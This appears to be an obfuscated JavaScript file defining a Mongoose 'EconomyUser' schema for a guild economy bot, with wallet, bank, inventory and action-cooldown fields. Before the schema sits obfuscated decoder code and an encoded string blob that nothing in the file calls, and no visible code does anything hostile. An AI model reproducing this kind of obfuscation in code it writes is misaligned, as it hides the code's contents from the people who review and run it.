var WpH7vP, q3WMle, ZRPjrR, WfkgqO, rBJHQX, gHDWuZl, PkPmp1, lrejecv;
const idTCKM = [0x0, 0x1, 0x8, 0xff, "length", 0x3f, 0x6, "fromCodePoint", 0x7, 0xc, "push", "undefined", 0xe7, 0x5, 0xee, 0xa, !0x0, 0x9, 0x10f, 0xf, 0x4, 0xe, 0xb, 0x1e4];
function YH4vLhi(WpH7vP) {
  var q3WMle = "bXR7BGhExk_JF8\"]lML/[jct&$wePYAHI%f+2:`oO,4dqTWaV.;!*1{D~UrmZ)(0SKzpv>u35n<6ig^=|y}@#CQ?N9s",
    ZRPjrR,
    WfkgqO,
    rBJHQX,
    gHDWuZl,
    PkPmp1,
    lrejecv,
    YH4vLhi;
  ZRPjrR = "" + (WpH7vP || ""), WfkgqO = ZRPjrR.length, rBJHQX = [], gHDWuZl = 0, PkPmp1 = 0, lrejecv = -1;
  for (YH4vLhi = 0; YH4vLhi < WfkgqO; YH4vLhi++) {
    var vPTi5G = q3WMle.indexOf(ZRPjrR[YH4vLhi]);
    if (vPTi5G === -1) continue;
    if (lrejecv < 0) {
      lrejecv = vPTi5G;
    } else {
      lrejecv += vPTi5G * 0x5b, gHDWuZl |= lrejecv << PkPmp1, PkPmp1 += (lrejecv & 0x1fff) > 0x58 ? 0xd : 14;
      do {
        rBJHQX.push(gHDWuZl & 255), gHDWuZl >>= 8, PkPmp1 -= 8;
      } while (PkPmp1 > 7);
      lrejecv = -1;
    }
  }
  if (lrejecv > -1) {
    rBJHQX.push((gHDWuZl | lrejecv << PkPmp1) & 255);
  }
  return sVcEauH(rBJHQX);
}
function vPTi5G(q3WMle, ZRPjrR) {
  return YH4vLhi(WpH7vP.slice(q3WMle, q3WMle + ZRPjrR));
}
WpH7vP = "Xg8}Rz)4ZcM:+ecJq_h9iNedW{C3SjHDXMxfhSK<Wx\"#hrWFp:^Es<7jKPjEwv2(~sYb?S0wxznB)xjH0[fTa~~mbB`r]R{j(hO_>(!@)|RC:&~mDwsDdXsf`+qOmg|j0g;_7D`AW{d4W!e7<dd&(&c9KSk}>C`+~|q{w2\"!5z\"~Azg_0wj9DYVDM/,r]s&1|ABsSiF@`v#H;,tuIk(HCiFR9)Wwp{#1m!TXu3,D3+I$GoY]dI]<rAmM<@E/Z&kUu_&B`7AJBVkA3;R]]WH;}|&Ey7[gwXDWzy7[g:aFR8(/r%l]VY.O@IrgQQJKZ`@7&k2CbfRFWd*gw_[,dmxkCfxIz!uHA3bunR+5kLybs9eB=9b08]xkNq^tP[ZSkY0aw/I$ROw8_woNKU@7&k2CA&FKNWKBAzxU\"<^e+d*1e}0[yr:eI(g;R!AnbB8_2mRS6MDfgpjHUv2gd|o/EuW*@H2dAHjiVRo6GxT/Lkn{%^717Z)*RG62dAHjibk6i2B0CWJKo0qQHPntC4qjmWg0yTrpBhh1Tm2dwDcRYWGbGfAk8QWZNFb9lLeNstuP23QSVXrAOW7MmEifqXT8HLyc3YyaiAJHIluvV8NwiwzevjFKSSAJE";
function _goQuwC() {
  var WpH7vP = [function () {
      return globalThis;
    }, function () {
      return global;
    }, function () {
      return window;
    }, function () {
      return new Function("return this")();
    }],
    q3WMle,
    ZRPjrR,
    WfkgqO;
  q3WMle = void 0x0, ZRPjrR = [];
  try {
    q3WMle = Object, ZRPjrR.push("".__proto__.constructor.name);
  } catch (e) {}
  vYvtWF: for (WfkgqO = 0; WfkgqO < WpH7vP.length; WfkgqO++) try {
    var rBJHQX;
    q3WMle = WpH7vP[WfkgqO]();
    for (rBJHQX = 0; rBJHQX < ZRPjrR.length; rBJHQX++) if (typeof q3WMle[ZRPjrR[rBJHQX]] === "undefined") continue vYvtWF;
    return q3WMle;
  } catch (e) {}
  return q3WMle || this;
}
q3WMle = _goQuwC() || {}, ZRPjrR = q3WMle.TextDecoder, WfkgqO = q3WMle.Uint8Array, rBJHQX = q3WMle.Buffer, gHDWuZl = q3WMle.String || String, PkPmp1 = q3WMle.Array || Array, lrejecv = function () {
  var WpH7vP = new PkPmp1(0x80),
    q3WMle,
    ZRPjrR;
  q3WMle = gHDWuZl.fromCodePoint || gHDWuZl.fromCharCode, ZRPjrR = [];
  return function (WfkgqO) {
    var rBJHQX, PkPmp1, lrejecv, YH4vLhi;
    PkPmp1 = void 0x0, lrejecv = WfkgqO.length, ZRPjrR.length = 0;
    for (YH4vLhi = 0; YH4vLhi < lrejecv;) {
      PkPmp1 = WfkgqO[YH4vLhi++], PkPmp1 <= 0x7f ? rBJHQX = PkPmp1 : PkPmp1 <= 0xdf ? rBJHQX = (PkPmp1 & 0x1f) << 6 | WfkgqO[YH4vLhi++] & 63 : PkPmp1 <= 0xef ? rBJHQX = (PkPmp1 & 15) << 12 | (WfkgqO[YH4vLhi++] & 63) << 6 | WfkgqO[YH4vLhi++] & 63 : gHDWuZl.fromCodePoint ? rBJHQX = (PkPmp1 & 7) << 0x12 | (WfkgqO[YH4vLhi++] & 63) << 12 | (WfkgqO[YH4vLhi++] & 63) << 6 | WfkgqO[YH4vLhi++] & 63 : (rBJHQX = 63, YH4vLhi += 0x3), ZRPjrR.push(WpH7vP[rBJHQX] || (WpH7vP[rBJHQX] = q3WMle(rBJHQX)));
    }
    return ZRPjrR.join("");
  };
}();
function sVcEauH(WpH7vP) {
  return typeof ZRPjrR !== "undefined" && ZRPjrR ? new ZRPjrR().decode(new WfkgqO(WpH7vP)) : typeof rBJHQX !== "undefined" && rBJHQX ? rBJHQX.from(WpH7vP).toString("utf-8") : lrejecv(WpH7vP);
}
function MocCbnz() {}
const QA56H4e = require("mongoose"),
  qqVx6T = new QA56H4e.Schema({
    userID: {
      type: String,
      required: true
    },
    guildID: {
      type: String,
      required: true
    },
    wallet: {
      type: Number,
      default: 0
    },
    bank: {
      type: Number,
      default: 0
    },
    bankCapacity: {
      type: Number,
      default: 0x9c4
    },
    inventory: {
      type: Array,
      default: []
    },
    daily: {
      type: Number,
      default: 0
    },
    work: {
      type: Number,
      default: 0
    },
    rob: {
      type: Number,
      default: 0
    },
    crime: {
      type: Number,
      default: 0
    },
    slots: {
      type: Number,
      default: 0
    },
    beg: {
      type: Number,
      default: 0
    },
    hunt: {
      type: Number,
      default: 0
    },
    mine: {
      type: Number,
      default: 0
    },
    fish: {
      type: Number,
      default: 0
    },
    dailyStreak: {
      type: Number,
      default: 0
    },
    loan: {
      type: Object,
      default: {
        amount: 0,
        lastTaken: 0
      }
    }
  });
function pcd1Jx() {
  pcd1Jx = function () {};
}
module.exports = QA56H4e.models.EconomyUser || QA56H4e.model("EconomyUser", qqVx6T);